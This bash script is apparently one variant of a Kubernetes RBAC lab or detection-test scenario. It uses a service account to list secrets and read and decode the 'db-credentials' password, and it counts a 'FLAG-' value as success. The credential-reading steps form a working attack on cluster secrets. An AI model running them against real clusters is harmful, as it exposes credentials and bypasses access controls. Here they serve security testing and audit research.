#!/usr/bin/env bash
# S1 / variant B: skip the permission check, go straight to listing and reading.
# Audit footprint: list secrets, get secrets/db-credentials.
SCENARIO="s1-rbac-secrets"; VARIANT="b"; NS="shop"; SA="web-sa"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
k get secrets >/dev/null 2>&1 || true                # list, then read
PW=$(k get secret db-credentials -o jsonpath='{.data.password}' 2>/dev/null | base64 -d 2>/dev/null || true)
END=$(ts)

[[ "$PW" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$PW'"
record_run "$G"
